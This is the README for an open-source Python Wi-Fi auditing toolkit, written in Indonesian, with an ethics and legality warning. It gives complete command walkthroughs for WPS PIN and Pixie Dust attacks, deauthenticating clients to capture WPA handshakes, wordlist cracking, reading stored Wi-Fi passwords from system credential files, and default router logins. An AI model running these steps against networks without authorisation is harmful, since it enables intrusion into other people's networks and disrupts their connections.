# wifi-audit

Terminal toolkit untuk audit Wi-Fi — **cross-platform**: Linux, macOS, Windows, WSL.

Zero dependency: hanya Python standard library. Tidak perlu `pip install`.

> ⚠️ **Etika & legalitas**
> Gunakan **hanya** pada jaringan yang kamu miliki, atau yang kamu punya izin
> eksplisit untuk mengaudit. Mengaudit jaringan tanpa izin bisa melanggar ToS
> ISP, aturan kampus/kantor, atau hukum lokal.

---

## Daftar isi

- [Fitur](#fitur)
- [Dukungan OS](#dukungan-os)
- [Instalasi](#instalasi)
- [Cara pakai](#cara-pakai)
- [Alur lengkap dari nol](#alur-lengkap-dari-nol)
- [Troubleshooting](#troubleshooting)
- [Catatan teknis WPA3](#catatan-teknis-wpa3)
- [Lisensi](#lisensi)

---

## Fitur

| Perintah | Fungsi | Butuh root/admin | Risiko |
|---|---|---|---|
| `saved` | Baca password Wi-Fi tersimpan di OS sendiri | kadang | Nol |
| `scan` | Daftar jaringan + jenis enkripsi | tidak | Nol |
| `check` | Cek dependensi & dukungan monitor mode | tidak | Nol |
| `wps` | Audit WPS PIN (reaver/bully) | ya | Butuh izin |
| `handshake` | Tangkap WPA handshake | ya | Butuh izin |
| `crack` | Brute-force `.cap` dengan wordlist | tidak | Butuh izin |

---

## Dukungan OS

| Fitur | Linux | macOS | Windows | WSL |
|---|---|---|---|---|
| `saved` | ✅ nmcli / file NM | ✅ networksetup + security | ✅ netsh | ✅ nmcli → fallback netsh.exe |
| `scan` | ✅ nmcli | ✅ airport | ✅ netsh wlan | ✅ nmcli → fallback netsh.exe |
| `check` | ✅ | ✅ | ✅ | ✅ |
| `wps` | ✅ | ⚠️ adapter-dependent | ⚠️ lewat WSL | ✅ |
| `handshake` | ✅ | ⚠️ terbatas | ⚠️ lewat WSL | ✅ |
| `crack` | ✅ | ✅ (brew) | ⚠️ lewat WSL | ✅ |

**Catatan jujur:** `saved` dan `scan` jalan **native di semua OS**. `wps`,
`handshake`, dan `crack` bergantung pada `aircrack-ng` + adapter yang support
**monitor mode** — di Windows itu paling gampang lewat WSL.

---

## Instalasi

### Linux

```bash
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x install.sh wifi_audit.py
./install.sh
```

Atau langsung tanpa install:

```bash
python3 wifi_audit.py scan
```

### macOS

```bash
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x wifi_audit.py
python3 wifi_audit.py saved

# opsional untuk fitur crack
brew install aircrack-ng
```

### Windows (native, PowerShell)

```powershell
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
python wifi_audit.py scan
python wifi_audit.py saved
```

Tidak perlu install apa-apa — `netsh` sudah ada di Windows.

### Windows lewat WSL2 (untuk fitur lengkap)

```bash
# di dalam WSL
sudo apt update
sudo apt install -y aircrack-ng reaver iw network-manager wordlists
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x wifi_audit.py
python3 wifi_audit.py check
```

> Catatan: WSL2 memakai virtual adapter, jadi monitor mode sulit. Kalau serius
> mau audit WPA/WPS, lebih baik pakai Linux native atau boot USB live.

---

## Cara pakai

Semua perintah punya `--help`, dan ada flag global `--no-color`:

```bash
wifi-audit --help
wifi-audit --version
wifi-audit --no-color scan
wifi-audit wps --help
```

---

### 1. `check` — cek dependensi & hardware

Wajib dijalankan paling awal. Menunjukan OS yang terdeteksi, tool yang ada,
dan apakah kartu Wi-Fi support monitor mode.

```bash
wifi-audit check
```

Contoh output (Linux):

```
[*] Sistem: Linux  |  Python 3.12.3  |  wifi-audit v1.1.0
[*] Dependensi:
    ✓ nmcli
    ✓ iw
    ✓ airodump-ng
    ✓ aireplay-ng
    ✓ aircrack-ng
    ✓ reaver
    ✓ wash
    ✗ bully  (opsional)

[*] Interface Wi-Fi:
phy#0
	Interface wlan0
		ifindex 3

[*] Dukungan monitor mode:
[✓] Kartu mendukung monitor mode
```

Contoh output (Windows):

```
[*] Sistem: Windows  |  Python 3.12.1  |  wifi-audit v1.1.0
[*] Dependensi:
    ✓ netsh
    ✗ aircrack-ng  (opsional (butuh WSL untuk monitor mode))
```

---

### 2. `scan` — daftar jaringan + jenis enkripsi

Menampilkan jaringan sekitar beserta BSSID, channel, dan **jenis enkripsi**.
Penting: jangan buang waktu audit jaringan WPA3.

```bash
wifi-audit scan
```

Contoh output:

```
   SSID                     BSSID                CH   SECURITY
------------------------------------------------------------------------
*  RumahSaya                AA:BB:CC:DD:EE:FF    6    WPA2
   CafeTetangga             11:22:33:44:55:66    1    WPA2 WPA3
   FreeWiFi                 99:88:77:66:55:44    11   --
```

- `*` = jaringan yang sedang terhubung
- `--` = terbuka, tanpa password
- **Catat BSSID dan CH** untuk langkah berikutnya

---

### 3. `saved` — baca password Wi-Fi yang tersimpan

**Ini satu-satunya perintah yang selalu berhasil** dan tanpa risiko. Membaca
password Wi-Fi yang pernah kamu hubungkan dari penyimpanan OS sendiri.

```bash
wifi-audit saved
```

Contoh output:

```
SSID                           PASSWORD
------------------------------------------------------------
RumahSaya                      rahasia123
Kantor                         (tidak terbaca — coba sudo)
```

**Manual kalau mau cek tanpa tool:**

```bash
# Linux
nmcli -s -g wifi-sec.psk connection show "NAMA_WIFI"
sudo cat /etc/NetworkManager/system-connections/*.nmconnection | grep psk

# Windows
netsh wlan show profile name="NAMA_WIFI" key=clear

# macOS
security find-generic-password -D AirPort -w "NAMA_WIFI"
```

**Bonus — password router sendiri:** buka `http://192.168.1.1` (atau
`192.168.0.1` / `192.168.10.1`), login `admin`/`admin` (lihat stiker router),
menu **Wireless / WLAN**.

---

### 4. `wps` — audit WPS PIN

Kalau router target mengaktifkan **WPS**, PIN-nya cuma 8 digit dan bisa
di-brute. Ini metode paling sering berhasil.

```bash
# 1. masuk monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# 2. audit (BSSID & CH dari hasil `scan`)
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --interface wlan0mon --pixie
```

**Opsi:**

| Flag | Fungsi |
|---|---|
| `--target` | BSSID target (wajib) |
| `--interface` | Interface monitor mode (default `wlan0mon`) |
| `--channel` | Channel target (disarankan diisi) |
| `--pixie` | Pixie Dust attack — jauh lebih cepat (chip Realtek/Ralink) |
| `--timeout` | Timeout per PIN dalam detik |

**Contoh lengkap:**

```bash
sudo wifi-audit wps \
  --target AA:BB:CC:DD:EE:FF \
  --channel 6 \
  --interface wlan0mon \
  --pixie
```

Kalau `--pixie` gagal, coba mode normal (brute PIN penuh — bisa jam-an):

```bash
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --channel 6 --interface wlan0mon
```

Kalau berhasil, reaver akan menampilkan `WPS PIN: '12345678'` dan
`WPA PSK: 'password_wifi'`.

**Manual:**

```bash
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -vv
sudo bully wlan0mon -b AA:BB:CC:DD:EE:FF -d 5
```

---

### 5. `handshake` — tangkap WPA handshake

Untuk target **WPA2 tanpa WPS**. Tunggu perangkat target terhubung (atau paksa
reconnect dengan deauth), lalu tangkap 4-way handshake.

**Terminal 1 — mulai capture:**

```bash
sudo airmon-ng start wlan0
sudo wifi-audit handshake \
  --target AA:BB:CC:DD:EE:FF \
  --channel 6 \
  --interface wlan0 \
  --output capture
```

**Terminal 2 — paksa client reconnect (opsional):**

```bash
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
```

Tunggu sampai muncul baris:

```
WPA handshake: AA:BB:CC:DD:EE:FF
```

lalu tekan **Ctrl+C**. File `capture-01.cap` akan tersimpan.

---

### 6. `crack` — brute-force `.cap` dengan wordlist

```bash
wifi-audit crack --cap capture-01.cap
```

Wordlist di-auto-detect kalau tidak diisi. Atau sebutkan manual:

```bash
wifi-audit crack \
  --cap capture-01.cap \
  --wordlist /usr/share/wordlists/rockyou.txt \
  --bssid AA:BB:CC:DD:EE:FF
```

Kalau berhasil:

```
KEY FOUND! [ rahasia123 ]
```

**Kalau `rockyou.txt` belum ada:**

```bash
# Linux
sudo apt install wordlists
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

**Realita:** hanya berhasil kalau password target **ada di wordlist**. Password
acak 12 karakter dengan simbol tidak akan terbuka dengan rockyou.

---

## Alur lengkap dari nol

### Linux / WSL

```bash
# ── 1. Siapkan ───────────────────────────────
git clone https://github.com/levinn68/wifi-audit.git
cd wifi-audit
chmod +x install.sh wifi_audit.py
./install.sh

# ── 2. Cek ───────────────────────────────────
wifi-audit check

# ── 3. Password sendiri (pasti berhasil) ────
wifi-audit saved

# ── 4. Lihat jaringan sekitar ───────────────
wifi-audit scan

# ── 5. Kalau target WPS ─────────────────────
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo wifi-audit wps --target AA:BB:CC:DD:EE:FF --channel 6 \
     --interface wlan0mon --pixie

# ── 6. Kalau target WPA2 (tanpa WPS) ────────
sudo wifi-audit handshake --target AA:BB:CC:DD:EE:FF \
     --channel 6 --interface wlan0 --output capture
#    (terminal lain, kalau perlu paksa reconnect)
#    sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c <CLIENT_MAC> wlan0mon
#    tunggu 'WPA handshake', lalu Ctrl+C

# ── 7. Crack ─────────────────────────────────
wifi-audit crack --cap capture-01.cap

# ── 8. Kembalikan Wi-Fi normal ──────────────
sudo airmon-ng stop wlan0mon
sudo service NetworkManager restart
```

### Windows (native)

```powershell
python wifi_audit.py check
python wifi_audit.py scan
python wifi_audit.py saved
```

### macOS

```bash
python3 wifi_audit.py check
python3 wifi_audit.py scan
python3 wifi_audit.py saved
```

---

## Troubleshooting

| Masalah | OS | Solusi |
|---|---|---|
| `Tool tidak ditemukan: nmcli` | Linux | `sudo apt install network-manager` |
| `Tool tidak ditemukan: airodump-ng` | Linux | `sudo apt install aircrack-ng` |
| `Butuh root` | Linux/macOS | jalankan dengan `sudo` |
| `'monitor' tidak terdeteksi` | Linux | adapter tidak support monitor mode |
| `monitor mode enable failed` | Linux | `sudo airmon-ng check kill` dulu |
| Wi-Fi mati setelah audit | Linux | `sudo airmon-ng stop wlan0mon` + `sudo service NetworkManager restart` |
| Reaver stuck di PIN sama | Linux | pakai `--pixie`, atau ganti `bully` |
| Handshake tak pernah tertangkap | Linux | kirim deauth, atau tunggu client reconnect |
| `KEY FOUND!` tidak muncul | semua | password tidak ada di wordlist |
| `saved` kosong | Linux | jalankan dengan `sudo` |
| `saved` kosong | Windows | pastikan bahasa Windows dikenali, atau jalankan `netsh wlan show profiles` manual |
| `saved` minta password | macOS | Keychain minta izin — klik Always Allow |
| Warna jadi kode aneh `[92m` | Windows lama | pakai `--no-color`, atau upgrade ke Windows Terminal |
| Karakter `✓` jadi aneh | Windows cp1252 | script otomatis fallback ke `+`/`x` |
| `airport: command not found` | macOS | pakai path lengkap (script sudah handle) atau `wdutil info` |

---

## Catatan teknis WPA3

**WPA3-SAE sulit di-brute offline.** Handshake-nya tidak menghasilkan cukup
material untuk verifikasi offline dengan wordlist biasa.

| Enkripsi | Metode | Kelayakan |
|---|---|---|
| WEP | capture + crack | Menit |
| WPS | PIN brute / pixie | Jam (pixie: detik) |
| WPA2-PSK | handshake + wordlist | Tergantung password |
| WPA3-SAE | khusus / GPU | Sulit sekali |

---

## Struktur project

```
wifi-audit/
├── wifi_audit.py   # CLI utama (stdlib only)
├── install.sh      # installer Linux
├── README.md       # dokumentasi ini
├── LICENSE         # MIT
└── .gitignore
```

---

## Lisensi

MIT — lihat [LICENSE](LICENSE).
